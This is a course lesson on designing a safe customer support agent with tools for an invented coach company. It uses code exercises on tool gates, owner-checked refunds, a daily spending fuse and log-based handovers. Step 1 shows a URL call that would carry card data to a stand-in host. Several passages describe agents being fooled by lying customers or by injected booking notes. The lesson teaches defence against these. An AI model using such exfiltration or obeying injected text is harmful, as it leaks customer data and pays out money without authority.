---
id: 10-agents/system-design-agents
title: System design: a support agent with tools
build: Your own design for a support agent, on one page. Then the parts that decide whether it is safe: a gate for every tool, a refund that trusts nothing the model says, a daily fuse, and the design with the fewest tools that still keeps every limit. At the end you score your page.
minutes: 20
moving: false
checked: 2026-12-26
review_after: 2027-06-24
needs: ["agent-loop", "tool-calling-basics", "eval-basics"]
widget: system-design-agents
sources:
  - Anthropic, Building effective agents, Appendix 1 | https://www.anthropic.com/engineering/building-effective-agents | 2024-12-19
  - Gupta et al. (Nubank), Building Customer Support AI Agents at 100M-User Scale | https://arxiv.org/abs/2606.08867 | 2026-06-07
  - Yao et al., τ-bench: A Benchmark for Tool-Agent-User Interaction in Real-World Domains | https://arxiv.org/abs/2406.12045 | 2024-06-17
---

A support agent looks like the easy case. The questions repeat, the answers are in your systems, and a person can take over at any time. Then somebody gives it the refund tool.

You have built the parts of an agent in this module. This lesson is about the page you write before you build: which tools it gets, who checks each one, and what the worst day looks like.

### What runs on this page

- **The company is invented.** Fernway sells coach tickets. Every number about it is ours.
- **No model runs.** Where the lesson needs a rate, such as "finishes 85 of 100 chats", it is a *guess* written down before building. We assume that the model can be fooled, and test the code around it.

## Predict

Fernway gets 2,000 support chats a day. The brief: **"An agent that solves our customers' problems, refunds included."** Today people answer every chat, about 6 minutes each. That is 200 hours a day. The company wants 70.

<predict-q id="p-first" kind="choice">

What should the first version be able to do?

- Only answer questions
- <span data-correct>Answer questions and change bookings, but not refund</span>
- Answer, change and refund, each with checks in code
- Everything, with a careful prompt

<div slot="reveal">

**Answers and changes.** With the guesses of this page, answers alone leave 89.5 hours for people. Changes bring it down to 65. The limit is kept, so the refund tool can wait.

The brief said "refunds included". But every tool that changes something is a door you must guard. Open the next door when a limit asks for it.

</div>
</predict-q>

### Your design first

Take six minutes, before you read on. Rough is fine. You will improve it later and score it.

<design-canvas id="fernway" placeholder="Goal and limits, as numbers. Tools: name, reads or changes, who checks. What the agent must never do. When a person takes over, and what they see. Failures. How you test it. Who gets it first…">

Design Fernway's support agent on one page.

You may assume: customers are logged in. Of 100 chats, 40 are questions about rules, 25 ask where the coach is, 18 want to change a booking, 12 want money back, and 5 are serious: somebody is hurt, a child is alone, a complaint. The largest fare is $120. A refund cannot be taken back.

</design-canvas>

## Play

Two tools change something. For each, choose who decides. **Model decides** means that no code check stands in front of the tool. **Code checks** tests a written rule and a daily cap, and passes what is outside the rule to a person. **Person approves** means that a person reads each request before it runs.

1. Start: neither is given. Which limit breaks? Fix it with **one** tool.
2. Set the refund to **Model decides**. Read the worst day.
3. Set it to **Person approves**, then to **Code checks**. Compare the hours.

<tool-desk id="desk"></tool-desk>

The player sends one refund through your setting, and then a lie.

<flow-player flow="one-refund" input-from="#desk" title="An honest refund, then a dishonest one"></flow-player>

"Worst day" answers one question: if every chat of a day ended in the most expensive wrong action that the design lets through, what would it cost? Engineers call that the [[blast radius|blast-radius]].

## The idea

**Design the agent as if the model will be fooled one day. Then make that day cheap.**

You cannot promise that a model never believes a lie. You can decide what a believed lie is able to do. This is the thinking behind a service account with few rights. One thing differs: a service does what its code says, and an agent's next request depends on text that strangers write.

<figure class="hand-note">
<svg viewBox="0 0 470 214" role="img" aria-label="The model asks. Code decides. From the login comes who is asking. From the booking comes how much. From the rule comes whether. From the model comes only which booking.">
  <text x="14" y="34" font-size="21">the model asks, code decides</text>
  <path class="ink hl" d="M12 44 Q140 50 276 42"/>
  <text x="14" y="82" font-size="18">who is asking?</text>
  <text x="230" y="82" font-size="17" class="soft">from the login</text>
  <text x="14" y="112" font-size="18">how much?</text>
  <text x="230" y="112" font-size="17" class="soft">from the booking</text>
  <text x="14" y="142" font-size="18">is it allowed?</text>
  <text x="230" y="142" font-size="17" class="soft">from the rule, and the fuse</text>
  <text x="14" y="172" font-size="18">which booking?</text>
  <text x="230" y="172" font-size="17">from the model. Only this</text>
  <path class="ink" d="M160 76 L220 76 M126 106 L220 106 M146 136 L220 136 M156 166 L220 166"/>
  <text x="14" y="204" font-size="15" class="soft">a lie can then only pick the wrong booking of the same customer</text>
</svg>
</figure>

A design for an agent answers four questions that a design for one model call does not have:

1. **Which tools**, and what stands in front of each?
2. **What is the most that can go wrong** in one call, and in one day?
3. **When does a person take over**, and what do they get?
4. **What counts as success**, when the agent says "done" by itself?

The steps around them (questions, limits, estimate, failures, evals, rollout) are those of [design 1](#/l/12-production/ai-system-design).

<predict-q id="p-prompt" kind="choice">

A colleague writes into the prompt: "Never refund a booking that belongs to somebody else." Is the rule in place?

- Yes, if the evals pass
- <span data-correct>No. It is advice to the model. The refund function must check the owner itself</span>
- Yes, if the model is strong enough

<div slot="reveal">

**No.** Keep the sentence, because it saves useless requests. But a prompt is text, and the customer writes text into the same window. A comparison of two ids in code has no opinion. If the check is missing in code, the agent lends its own rights to whoever talks to it: a [[confused deputy|confused-deputy]].

</div>
</predict-q>

## Code along

### Step 1: a gate for every tool

Nine tools were requested. Each needs one of four answers:

- `"leave out"`: the model could send data to an address that it picks. Such a tool turns any fooled moment into a leak.
- `"run"`: it only reads.
- `"check"`: it changes something, and one wrong use costs at most $150. Code checks it.
- `"person"`: it changes something, and costs more.

<py-cell id="s1-gate" title="Step 1 · what stands in front of each tool" uses="coach_desk">
<script type="text/x-python" data-part="starter">
def gate(tool):
    if ____:                        # tool["sends_to"] is "nobody", "the address on file" or "anyone"
        return "leave out"
    if ____:                        # tool["writes"] is True when it changes something
        return "run"
    return "check" if ____ else "person"

for tool in TOOLS:
    print(f"{tool['name']:18} changes: {str(tool['writes']):5}  one wrong use: ${tool['loss']:<5} -> {gate(tool)}")
</script>
<script type="text/x-python" data-part="solution">
def gate(tool):
    if tool["sends_to"] == "anyone":
        return "leave out"
    if not tool["writes"]:
        return "run"
    return "check" if tool["loss"] <= 150 else "person"

for tool in TOOLS:
    print(f"{tool['name']:18} changes: {str(tool['writes']):5}  one wrong use: ${tool['loss']:<5} -> {gate(tool)}")
</script>
<script type="text/x-python" data-part="check">
_g = {t["name"]: gate(t) for t in TOOLS}
assert _g["send_ticket_again"] != "leave out", "send_ticket_again goes to the address on file, which the model cannot choose. Only \"anyone\" is left out."
assert _g["open_link"] == "leave out", f"open_link only reads, but the model picks the address, and an address can carry data out. Yours: {_g['open_link']!r}. Test sends_to first."
assert _g["get_booking"] == "run", f"get_booking changes nothing, so it runs. Yours: {_g['get_booking']!r}. The second test is `not tool[\"writes\"]`."
assert _g["refund_a_group"] == "person", f"A wrong group refund costs $4,800. Yours: {_g['refund_a_group']!r}. Compare tool[\"loss\"] with 150."
assert _g["refund"] == "check" and _g["change_booking"] == "check", f"One refund costs at most $120 and one change $40: both are \"check\". Yours: {_g['refund']!r} and {_g['change_booking']!r}."
assert gate({"writes": True, "loss": 150, "sends_to": "nobody"}) == "check", "Exactly $150 is still allowed: use <=."
</script>
<div data-hint>The first test compares <code>tool["sends_to"]</code> with <code>"anyone"</code>.</div>
<div data-hint>Then <code>not tool["writes"]</code>, and last <code>tool["loss"] &lt;= 150</code>.</div>
</py-cell>

`open_link` is the surprise. It reads. But `open_link("https://example.com/?card=...")` also sends. A tool with a free destination is a way out, whatever its name says. Sending counts as a change, so `send_ticket_again`, which can only reach the address on file, is `"check"`.

A gate only sorts. The pause for a person has [its own lesson](#/l/10-agents/human-approval).

### Step 2: a refund that trusts nothing

The function gets two things. `customer` comes from the login. `args` comes from the model. Fill in the owner check and the amount.

<py-cell id="s2-refund" title="Step 2 · what the model may not decide" uses="coach_desk">
<script type="text/x-python" data-part="starter">
def refund(customer, args, bookings):
    booking = bookings.get(args.get("booking_id"))
    if booking is None or ____:                      # not this customer's booking
        return {"status": "not found"}
    if booking["refunded"]:
        return {"status": "already refunded", "amount": booking["refunded"]}
    if booking["hours_left"] < 24:                   # outside the written rule
        return {"status": "ask a person"}
    booking["refunded"] = ____                       # how much?
    return {"status": "refunded", "amount": booking["refunded"]}

bookings = fresh()                                   # B3 belongs to C3 and cost $36. B9 belongs to C9
print(refund("C3", {"booking_id": "B3", "amount": 500}, bookings))
print(refund("C3", {"booking_id": "B3"}, bookings))
print(refund("C3", {"booking_id": "B9", "customer": "C9"}, bookings))
print(refund("C4", {"booking_id": "B4"}, bookings))
</script>
<script type="text/x-python" data-part="solution">
def refund(customer, args, bookings):
    booking = bookings.get(args.get("booking_id"))
    if booking is None or booking["owner"] != customer:
        return {"status": "not found"}
    if booking["refunded"]:
        return {"status": "already refunded", "amount": booking["refunded"]}
    if booking["hours_left"] < 24:                   # outside the written rule
        return {"status": "ask a person"}
    booking["refunded"] = booking["fare"]
    return {"status": "refunded", "amount": booking["refunded"]}

bookings = fresh()                                   # B3 belongs to C3 and cost $36. B9 belongs to C9
print(refund("C3", {"booking_id": "B3", "amount": 500}, bookings))
print(refund("C3", {"booking_id": "B3"}, bookings))
print(refund("C3", {"booking_id": "B9", "customer": "C9"}, bookings))
print(refund("C4", {"booking_id": "B4"}, bookings))
</script>
<script type="text/x-python" data-part="check">
def _r(customer, args, b=None):
    b = b if b is not None else fresh()
    try:
        return refund(customer, args, b)
    except KeyError as e:
        raise AssertionError(f"Your function reads {e} from args, and the model did not send it. Take the owner from `customer` and the amount from the booking.") from None
assert _r("C3", {"booking_id": "B3"})["status"] == "refunded", f"C3 owns B3, and it leaves in 30 hours, so it is refunded. Yours: {_r('C3', {'booking_id': 'B3'})}. The gap is true when it is NOT theirs."
assert _r("C3", {"booking_id": "B9", "customer": "C9"})["status"] == "not found", "The model wrote customer C9 into its request, and your function believed it. Compare booking['owner'] with `customer`, which comes from the login."
_a = _r("C3", {"booking_id": "B3", "amount": 500})
assert _a["amount"] == 36, f"B3 cost $36. Yours paid {_a['amount']}. The amount comes from booking['fare'], never from args."
_b = fresh(); _r("C3", {"booking_id": "B3"}, _b)
assert _r("C3", {"booking_id": "B3"}, _b)["status"] == "already refunded", "The second request for B3 must not pay again. Store the amount in booking['refunded']."
</script>
<div data-hint>Compare <code>booking["owner"]</code> with the customer from the login.</div>
<div data-hint>The amount is <code>booking["fare"]</code>, whatever the model asked for.</div>
</py-cell>

The third answer says "not found", not "not yours". A stranger should not learn that B9 exists, so the agent tells the customer only that no such booking was found. The second is safe to repeat, which matters because [agents do repeat](#/l/10-agents/checkpoints-and-resuming).

Better still, take `amount` and `customer` out of the tool's description. What the model cannot fill in, it cannot get wrong.

<figure class="hand-note" data-side="margin">
<svg viewBox="0 0 310 190" role="img" aria-label="refund with booking, amount and customer is crossed out. refund with only the booking id is right.">
  <text x="14" y="32" font-size="18">refund(booking, amount,</text>
  <text x="66" y="56" font-size="18">customer)</text>
  <path class="ink no" d="M10 48 L226 22"/>
  <text x="14" y="104" font-size="18">refund(booking)</text>
  <path class="ink hl" d="M12 112 Q70 118 142 111"/>
  <text x="14" y="146" font-size="15" class="soft">an argument the tool does not have</text>
  <text x="14" y="168" font-size="15" class="soft">is an argument nobody can fake</text>
</svg>
</figure>

### Step 3: hours of people

Which design keeps the 70 hours? A chat ends in one of two ways: the agent finishes it, or a person takes over for 6 minutes. The guesses: the agent finishes 85 of 100 chats that it may finish. Of the changes and refunds, 80 of 100 are inside the written rule.

<py-cell id="s3-hours" title="Step 3 · the fewest tools that keep every limit" uses="coach_desk">
<script type="text/x-python" data-part="starter">
def people_hours(design, needs):
    chats = needs["chats"]
    solved = chats * 65 / 100 * SOLVES / 100                     # 65 of 100 chats are only questions
    approvals = 0
    for tool in ("change", "refund"):
        tried = chats * KINDS[tool] / 100 * SOLVES / 100
        if design[tool] == "check":
            solved += ____                                       # only what is inside the rule (INSIDE of 100)
        elif design[tool] in ("free", "person"):
            solved += tried
        if design[tool] == "person":
            approvals += tried                                   # 1 minute each
    return (____ * 6 + approvals * 1) / 60                       # chats that a person takes over, 6 minutes each

for d in DESIGNS:
    broken = broken_limits(d, NEEDS)
    print(f"{d['name']:16} {people_hours(d, NEEDS):5.1f} h   worst day ${worst_day(d, NEEDS):>7,}   {wrong_month(d, NEEDS):3.0f} wrong a month   {', '.join(broken) or 'fits'}")
print("\nfewest tools that fit:", choose(NEEDS))
</script>
<script type="text/x-python" data-part="solution">
def people_hours(design, needs):
    chats = needs["chats"]
    solved = chats * 65 / 100 * SOLVES / 100                     # 65 of 100 chats are only questions
    approvals = 0
    for tool in ("change", "refund"):
        tried = chats * KINDS[tool] / 100 * SOLVES / 100
        if design[tool] == "check":
            solved += tried * INSIDE / 100
        elif design[tool] in ("free", "person"):
            solved += tried
        if design[tool] == "person":
            approvals += tried                                   # 1 minute each
    return ((chats - solved) * 6 + approvals * 1) / 60           # chats that a person takes over, 6 minutes each

for d in DESIGNS:
    broken = broken_limits(d, NEEDS)
    print(f"{d['name']:16} {people_hours(d, NEEDS):5.1f} h   worst day ${worst_day(d, NEEDS):>7,}   {wrong_month(d, NEEDS):3.0f} wrong a month   {', '.join(broken) or 'fits'}")
print("\nfewest tools that fit:", choose(NEEDS))
</script>
<script type="text/x-python" data-part="check">
_h = lambda c, r, n=2000: people_hours({"change": c, "refund": r}, {**NEEDS, "chats": n})
assert abs(_h("off", "off") - 110.5) > 0.01, "That is the time for the chats that the agent finished. People take the rest: chats - solved."
assert abs(_h("off", "off") - 89.5) < 0.01, f"Without tools the agent finishes 1,105 of 2,000 chats. The other 895 take 6 minutes each: 89.5 hours. Yours: {_h('off', 'off'):.1f}."
assert abs(_h("check", "off") - 58.9) > 0.01, "You counted every change. With \"check\", those outside the written rule go to a person: tried * INSIDE / 100."
assert abs(_h("check", "off") - 65.02) < 0.01, f"With checked changes it is 65.0 hours. Yours: {_h('check', 'off'):.1f}. Multiply tried by INSIDE / 100."
assert abs(_h("check", "person") - 48.02) < 0.05, f"With a person who approves refunds it is about 48 hours. Yours: {_h('check', 'person'):.1f}."
</script>
<div data-hint>INSIDE is 80, "of 100". So the share is <code>INSIDE / 100</code>.</div>
<div data-hint>People take over <code>(chats - solved)</code>.</div>
</py-cell>

"Trust the model" saves the most hours and breaks the two other limits: at most $5,000 lost on the worst day, and at most 70 wrong changes and refunds a month. "+ refunds" also fits. We take the one with fewer doors, and write down when it stops: 70 hours are used up at 2,153 chats a day.

You saw one more thing in Play. "Person approves" costs 48.0 hours and "Code checks" 48.7. A person who only confirms is about as cheap as a rule in code, because the rule sends its difficult cases to a person for the full six minutes.

### Step 4: the fuse

Checks look at one request. A fooled agent can send 2,000 correct-looking ones. So put one number in front of all of them: dollars per day.

<py-cell id="s4-fuse" title="Step 4 · a limit nobody can argue with" uses="coach_desk">
<script type="text/x-python" data-part="starter">
class Fuse:
    def __init__(self, limit):
        self.limit, self.paid = limit, 0

    def allow(self, amount):
        if ____:                          # would this one go over the limit?
            return False
        ____                              # remember it
        return True

fuse = Fuse(3000)
paid = sum(120 for request in range(2000) if fuse.allow(120))
print(f"2,000 requests of $120. Without a fuse ${2000 * 120:,}, with one ${paid:,}")
</script>
<script type="text/x-python" data-part="solution">
class Fuse:
    def __init__(self, limit):
        self.limit, self.paid = limit, 0

    def allow(self, amount):
        if self.paid + amount > self.limit:
            return False
        self.paid += amount
        return True

fuse = Fuse(3000)
paid = sum(120 for request in range(2000) if fuse.allow(120))
print(f"2,000 requests of $120. Without a fuse ${2000 * 120:,}, with one ${paid:,}")
</script>
<script type="text/x-python" data-part="check">
_f = Fuse(100)
_got = [_f.allow(60), _f.allow(60), _f.allow(40), _f.allow(1)]
assert _got[0] is True, "The first $60 of $100 must pass."
assert _got[1] is False, "After $60, another $60 would make $120. Test self.paid + amount against the limit, and add to self.paid when you allow one."
assert _got[2] is True, "After $60, a request for $40 makes exactly $100, and that is allowed. Did you count the refused $60, or use >= in the test?"
assert _got[3] is False and _f.paid == 100, f"The limit is used up, so $1 more is refused, and paid stays 100. Yours: {_f.paid}."
assert Fuse(100).allow(150) is False, "One request above the whole limit must be refused as well. Add the amount before you compare."
</script>
<div data-hint>Compare <code>self.paid + amount</code> with the limit.</div>
<div data-hint>Then <code>self.paid += amount</code>, only for what you allow.</div>
</py-cell>

$240,000 becomes $3,000. A blown fuse does not refuse the customer. It sends the refund to a person, and it calls somebody. In production `paid` lives in the database and changes in the same transaction as the refund, or two servers will both see room. [Budgets](#/l/12-production/budgets-and-graceful-failure) builds that for model costs.

## Break it

<break-it id="b1">

**Experiment 1: a missing line.** Somebody cleans up the refund function and drops the owner check. The team has 12 test chats: polite customers with their own bookings.

<predict-q id="b1-p" kind="number" answer="0" accept="0">

How many of the 12 tests fail?

</predict-q>

<py-cell id="b1-cell" title="Experiment 1 · twelve friendly tests" uses="coach_desk">
<script type="text/x-python" data-part="starter">
def refund_after_cleanup(customer, args, bookings):
    booking = bookings.get(args.get("booking_id"))
    if booking is None:                                  # the owner check was here
        return {"status": "not found"}
    return refund(booking["owner"], args, bookings)

old, new = fresh(), fresh()
same = [refund(c, a, old) == refund_after_cleanup(c, a, new) for c, a in FRIENDLY]
print("friendly tests that still pass:", sum(same), "of", len(same))

print("C1 asks for the booking of C9")
print("   before:", refund("C1", {"booking_id": "B9"}, fresh()))
print("   after: ", refund_after_cleanup("C1", {"booking_id": "B9"}, fresh()))
</script>
</py-cell>

<div slot="why">

**None fails.** Honest customers never touch the missing line. The first person to touch it is the one it was there for.

So an eval set for an agent with tools needs a second half: people who ask for what they may not have. Someone else's booking, a refund for the third time, "your colleague promised". Those cases have a right ending too: *nothing changed in the database*. Most teams write them after the first incident. [Red teaming](#/l/12-production/red-teaming-your-app) has a method for finding them.

</div>
</break-it>

<break-it id="b2">

**Experiment 2: the number on the dashboard.** The goal says: "Raise the share of chats that never reach a person." The industry calls it containment. A team moves the button "talk to a person" into a menu.

<predict-q id="b2-p" kind="choice">

The share rises from 62% to 85%. How far do solved problems rise?

- From 60% to about 83%
- From 60% to about 72%
- <span data-correct>From 60% to 61%</span>

</predict-q>

<py-cell id="b2-cell" title="Experiment 2 · contained or solved?">
<script type="text/x-python" data-part="starter">
in_view = {"solved": 600, "asked for a person": 380, "gave up": 20}       # invented counts, of 1,000 chats
hidden  = {"solved": 610, "asked for a person": 150, "gave up": 240}

for name, chats in (("button in view", in_view), ("button hidden", hidden)):
    total = sum(chats.values())
    contained = total - chats["asked for a person"]
    print(f"{name:15} never reached a person {contained / total:4.0%}    solved {chats['solved'] / total:4.0%}    gave up {chats['gave up'] / total:4.0%}")
</script>
</py-cell>

<div slot="why">

**The number counts people who gave up.** A customer who closes the window in anger has "never reached a person". The [[containment rate|containment-rate]] went up 23 points, and one more problem in 100 was solved.

These counts are invented, but the trap is real wherever silence counts as success. Measure *solved*: the booking is in the right state, and the customer did not write again within a few days. Watch "asked for a person" beside it, as a signal and not as a target.

</div>
</break-it>

## In real models

Improve your page now. Then score it.

<scoring-guide for="fernway">

One point for each "yes". Check your text, not what you meant.

1. It has a goal that says *solved*, and at least three limits with numbers. One is dollars on the worst day.
2. Every tool is listed with "reads" or "changes", and with what stands in front of it.
3. No tool lets the model choose a free address, a recipient or an amount.
4. The owner of a booking is checked in code, against the login.
5. There is a limit per action **and** a limit per day.
6. The serious 5 in 100 go to a person at once, by a rule that also works when the model is down.
7. The customer can ask for a person at any time. The person sees what was looked up and what was done.
8. The first version leaves something out, and says which number would bring it in.
9. The tests include people who ask for what they may not have.
10. It starts with a few customers, with a rule to stop and a switch that turns off the changing tools alone.

**8 to 10:** ready for a review. **5 to 7:** add what is missing. **Under 5:** start again from the tool list.

One good first version: `search_rules`, `get_booking`, `coach_position`, `change_booking` with checks in code, `send_ticket_again` to the address on file, and `hand_over`. Refunds go to a person with the case prepared. At about 2,150 chats a day the hours run out, and refunds come next.

</scoring-guide>

What we expect to last:

- **Rights live in code.** The prompt explains the rules. The tools enforce them.
- **Reads first, changes one at a time.**
- **The worst day is a number in the design**, next to the average day.
- **The handover is a feature**, with its own tests.
- **Success is the state of the world**, not the last sentence of the chat.

Anthropic lists customer support as one of two promising uses of agents. Two of its reasons: refunds and ticket updates "can be handled programmatically", and "Success can be clearly measured through user-defined resolutions". The same article warns of "the potential for compounding errors".

How reliable is this kind of agent? τ-bench tested agents with tools and a written policy, on simulated customers. In 2024 the best ones solved under half of the tasks. The paper's other number is the useful one: the chance to solve the same retail task eight times in a row was below 25%. The models are old by now. The habit is not: [test each case several times](#/l/11-evals/repeated-runs).

### A bank adds its tools one by one

<wild-card id="nubank-support-tools-one-by-one" ask></wild-card>

**What to do with this as an engineer**

1. List the tools somebody wants. Strike the ones with a free destination.
2. For each tool that changes something, write the most that one wrong call can cost.
3. Take away every argument that code can fill in itself.
4. Set the daily fuse, and decide who is called when it blows.
5. Write ten hostile test chats before the first friendly demo.

## Go deeper

### How big should the fuse be?

Too small, and it stops honest days. Too big, and it protects nothing. You have a good source: the refunds that people paid out on past days. Here are thirty invented ones. Two were snow days with cancelled coaches.

Write `stopped`, the number of days a cap would have cut short, and use it to find the smallest cap that stops at most `allowed` of them.

<py-cell id="d1-cap" title="Exercise · choose the fuse from old days">
<script type="text/x-python" data-part="starter">
DAYS = [1450, 1720, 1610, 1980, 2240, 2610, 1890, 1530, 1660, 1740, 2050, 2310, 2700, 1820, 1490,
        4900, 6200, 2150, 1930, 1580, 1700, 1640, 2020, 2280, 2550, 1870, 1510, 1690, 1760, 2090]

def stopped(cap, days):
    return ____

def smallest_cap(days, allowed, step=500):
    cap = step
    while ____:
        cap += step
    return cap

for allowed in (0, 1, 2):
    cap = smallest_cap(DAYS, allowed)
    print(f"at most {allowed} of {len(DAYS)} days stopped: cap ${cap:,}. That is also the most a bad day can cost")
</script>
<script type="text/x-python" data-part="solution">
DAYS = [1450, 1720, 1610, 1980, 2240, 2610, 1890, 1530, 1660, 1740, 2050, 2310, 2700, 1820, 1490,
        4900, 6200, 2150, 1930, 1580, 1700, 1640, 2020, 2280, 2550, 1870, 1510, 1690, 1760, 2090]

def stopped(cap, days):
    return sum(1 for day in days if day > cap)

def smallest_cap(days, allowed, step=500):
    cap = step
    while stopped(cap, days) > allowed:
        cap += step
    return cap

for allowed in (0, 1, 2):
    cap = smallest_cap(DAYS, allowed)
    print(f"at most {allowed} of {len(DAYS)} days stopped: cap ${cap:,}. That is also the most a bad day can cost")
</script>
<script type="text/x-python" data-part="check">
assert stopped(100, [50, 100, 150, 200]) != 3, "A day of exactly the cap is not stopped: count days ABOVE the cap."
assert stopped(100, [50, 100, 150, 200]) == 2, f"Of 50, 100, 150 and 200, two are above a cap of 100. Yours: {stopped(100, [50, 100, 150, 200])}. Count the days, do not add them up."
assert smallest_cap(DAYS, 0) == 6500, f"The largest day was $6,200, so with steps of $500 the cap is $6,500. Yours: {smallest_cap(DAYS, 0)}."
assert smallest_cap(DAYS, 2) == 3000, f"If two days may be stopped, $3,000 is enough. Yours: {smallest_cap(DAYS, 2)}. Raise the cap while stopped(cap, days) is greater than allowed."
</script>
<div data-hint><code>sum(1 for day in days if day > cap)</code></div>
<div data-hint>Raise the cap <code>while stopped(cap, days) > allowed</code>.</div>
</py-cell>

$3,000 lets the normal days through and stops both snow days. So a good `allowed` here is 2, the number of unusual days. Is stopping them bad? On a snow day many people want their money at once, and exactly then the robot stops and staff are busy. Three ways out:

- **A person raises the cap for one day**, with a reason in the log. That takes a minute, if somebody has the right and knows how.
- **A second pool for cancelled coaches.** The company's own data says that the coach did not run, so the refund needs no judgement.
- **A cap per customer** beside the daily one. A leak through one account then stops early.

A fuse at $6,500 "so that it never disturbs" makes every other day more dangerous for the sake of one.

### What the person gets

The agent gives up and a person takes over. If they must ask everything again, the customer pays for the experiment. Many designs let the model write the summary. The model may write "I refunded the ticket" when the tool said no.

Build the facts from the log of tool calls. Let the model add a sentence, marked as the model's.

<py-cell id="d2-handover" title="Exercise · facts from the log" uses="coach_desk">
<script type="text/x-python" data-part="starter">
LOG = [
    {"tool": "get_booking", "ok": True, "result": "B4: 42 dollars, leaves in 5 hours"},
    {"tool": "send_ticket_again", "ok": True, "result": "sent to the address on file"},
    {"tool": "refund", "ok": False, "result": "ask a person: under 24 hours"},
]
MODEL_SAYS = "I refunded the ticket and sent it again."
READS = {t["name"] for t in TOOLS if not t["writes"]}

def handover(log):
    return {"seen": [e["result"] for e in log if ____],              # reads that worked
            "done": [e["tool"] for e in log if ____],                # changes that worked
            "not done": [f"{e['tool']}: {e['result']}" for e in log if not e["ok"]]}

print("the model says:", MODEL_SAYS)
for part, lines in handover(LOG).items():
    print(f"{part:9}", lines)
</script>
<script type="text/x-python" data-part="solution">
LOG = [
    {"tool": "get_booking", "ok": True, "result": "B4: 42 dollars, leaves in 5 hours"},
    {"tool": "send_ticket_again", "ok": True, "result": "sent to the address on file"},
    {"tool": "refund", "ok": False, "result": "ask a person: under 24 hours"},
]
MODEL_SAYS = "I refunded the ticket and sent it again."
READS = {t["name"] for t in TOOLS if not t["writes"]}

def handover(log):
    return {"seen": [e["result"] for e in log if e["ok"] and e["tool"] in READS],
            "done": [e["tool"] for e in log if e["ok"] and e["tool"] not in READS],
            "not done": [f"{e['tool']}: {e['result']}" for e in log if not e["ok"]]}

print("the model says:", MODEL_SAYS)
for part, lines in handover(LOG).items():
    print(f"{part:9}", lines)
</script>
<script type="text/x-python" data-part="check">
_h = handover(LOG)
assert "refund" not in _h["done"], "The refund did not happen: its entry has ok False. The person would tell the customer that the money is on its way. Test e['ok'] as well."
assert "get_booking" not in _h["done"], "get_booking only reads. It belongs to \"seen\". Test whether e['tool'] is in READS."
assert _h["done"] == ["send_ticket_again"], f"One change worked: send_ticket_again. Yours: {_h['done']}."
assert _h["seen"] == ["B4: 42 dollars, leaves in 5 hours"], f"One read worked. Yours: {_h['seen']}. Take entries that are ok and whose tool is in READS."
assert handover([{"tool": "get_booking", "ok": False, "result": "timeout"}])["seen"] == [], "A read that failed has shown nothing. Test e['ok']."
</script>
<div data-hint>Each condition has two parts: <code>e["ok"]</code>, and whether <code>e["tool"]</code> is in <code>READS</code>.</div>
<div data-hint>For changes: <code>e["ok"] and e["tool"] not in READS</code></div>
</py-cell>

The step log of [tracing an agent](#/l/10-agents/tracing-an-agent) already has these entries. A handover is a view of it.

<figure class="hand-note">
<svg viewBox="0 0 460 186" role="img" aria-label="A handover card. Seen, from the log. Done, from the log. Not done, from the log. The customer wants, in the customer's words. The model thinks, marked as the model's.">
  <path class="ink" d="M12 12 Q230 6 446 13 Q452 90 446 172 Q230 180 13 173 Q7 90 12 12 Z"/>
  <text x="28" y="44" font-size="18">seen · done · not done</text>
  <text x="266" y="44" font-size="16" class="soft">from the log: facts</text>
  <path class="ink hl" d="M26 52 Q110 58 216 51"/>
  <text x="28" y="88" font-size="18">the customer's own words</text>
  <text x="266" y="88" font-size="16" class="soft">copied, not retold</text>
  <text x="28" y="126" font-size="18">"I think they want..."</text>
  <text x="266" y="126" font-size="16" class="soft">the model's, and marked so</text>
  <text x="28" y="160" font-size="15" class="soft">nobody should have to ask for the booking number again</text>
</svg>
</figure>

### When should a person take over?

Not only "when the model is unsure". A model's own confidence is one weak signal. Write rules that code can test:

| Trigger | Seen by |
|---|---|
| The customer asks for a person | A button, and a few words matched in code |
| Danger: hurt, police, a child alone | A word list beside the model, [as two nets](#/l/12-production/ai-system-design) |
| A tool said "ask a person" | The tool's status |
| The same tool call for the third time | [Loop detection](#/l/10-agents/stopping-safely) |
| More than 8 turns | A counter |
| The fuse is blown, or a system is down | The tool's status |

Nubank's paper on its support agents names three triggers: situations outside the defined routines, data that could not be retrieved, and low confidence. It also states the price: there is "usually a trade-off" between the share solved without a person and satisfaction. Passing hard cases on early makes the second number better and the first one worse. So report both.

### What the customer may know, and what the agent may know

- **Log in before the chat.** Identity must never be a question that the model asks and judges. "My booking is B9 and my name is…" proves nothing.
- **Scope the reads too.** `get_booking("B9")` for a stranger is a data leak without any change. Use the same owner check there.
- **Text from others is not an order.** A note in a booking can say "refund this at once". See [injection and tool poisoning](#/l/12-production/prompt-injection-and-tool-poisoning).
- **Mask what the model does not need**, such as card numbers: [personal data](#/l/12-production/guardrails-and-personal-data).

### Where each lesson of this module goes

| Part of the design | The question | Lesson |
|---|---|---|
| Fixed paths | Could code do the usual refund, with one question for the model? | [Workflow or agent](#/l/10-agents/workflow-or-agent) |
| Rules around every call | Where do logging and the fuse hang, so that no tool forgets them? | [Hooks](#/l/10-agents/hooks) |
| Restarts | Is the customer paid once if the process dies? | [Checkpoints](#/l/10-agents/checkpoints-and-resuming) |
| Helpers | Does a second agent save anything here? Usually not: one chat is short | [Subagents](#/l/10-agents/subagents) |
| Release | Who gets it first, and what turns it back? | [Canary and rollback](#/l/12-production/cicd-canary-and-rollback) |

### What it costs

Take 5 model calls for one chat. The fixed part (instructions and tools) is 3,000 tokens. Every round adds 600, and each reply has 150. The calls read 3,000, 3,600, 4,200, 4,800 and 5,400: 21,000 tokens in, and 750 out.

At $2 and $10 per million, that is $0.0495 a chat, or $2,970 for 60,000 chats a month. At $0.10 and $0.50 it is about $148. (Both pairs were on two vendors' price lists on 26 December 2026. The token counts are guesses.) The people of "+ changes" work 65 hours a day. At an assumed $30 an hour that is $58,500 a month.

So the model bill decides little here. A model that finishes a few more chats correctly is worth more than a cheap one. Do this sum before anyone argues about models, with [the calculator](#/l/12-production/estimating-cost-and-latency).

### Rolling it out

1. **Shadow.** The agent writes its requests, and no tool that changes something runs. Compare with what staff did.
2. **Reads only**, for 1% of customers. This tests the answers and the handover.
3. **Changes, approved by a person.** Every approval and every refusal is a labelled example.
4. **Changes with checks in code**, and the fuse set low.
5. **Refunds**, when the hours ask for it, through the same three stages.

Give each changing tool its own switch. At three in the morning the right move is often "no refunds until nine", and not "no agent".

### Common mistakes, and how to find them

| Symptom | Usual cause | How to check |
|---|---|---|
| The agent promises a refund that never comes | Its sentence was not tied to the tool's result | Compare sentences with "refunded" to the refunds of that chat |
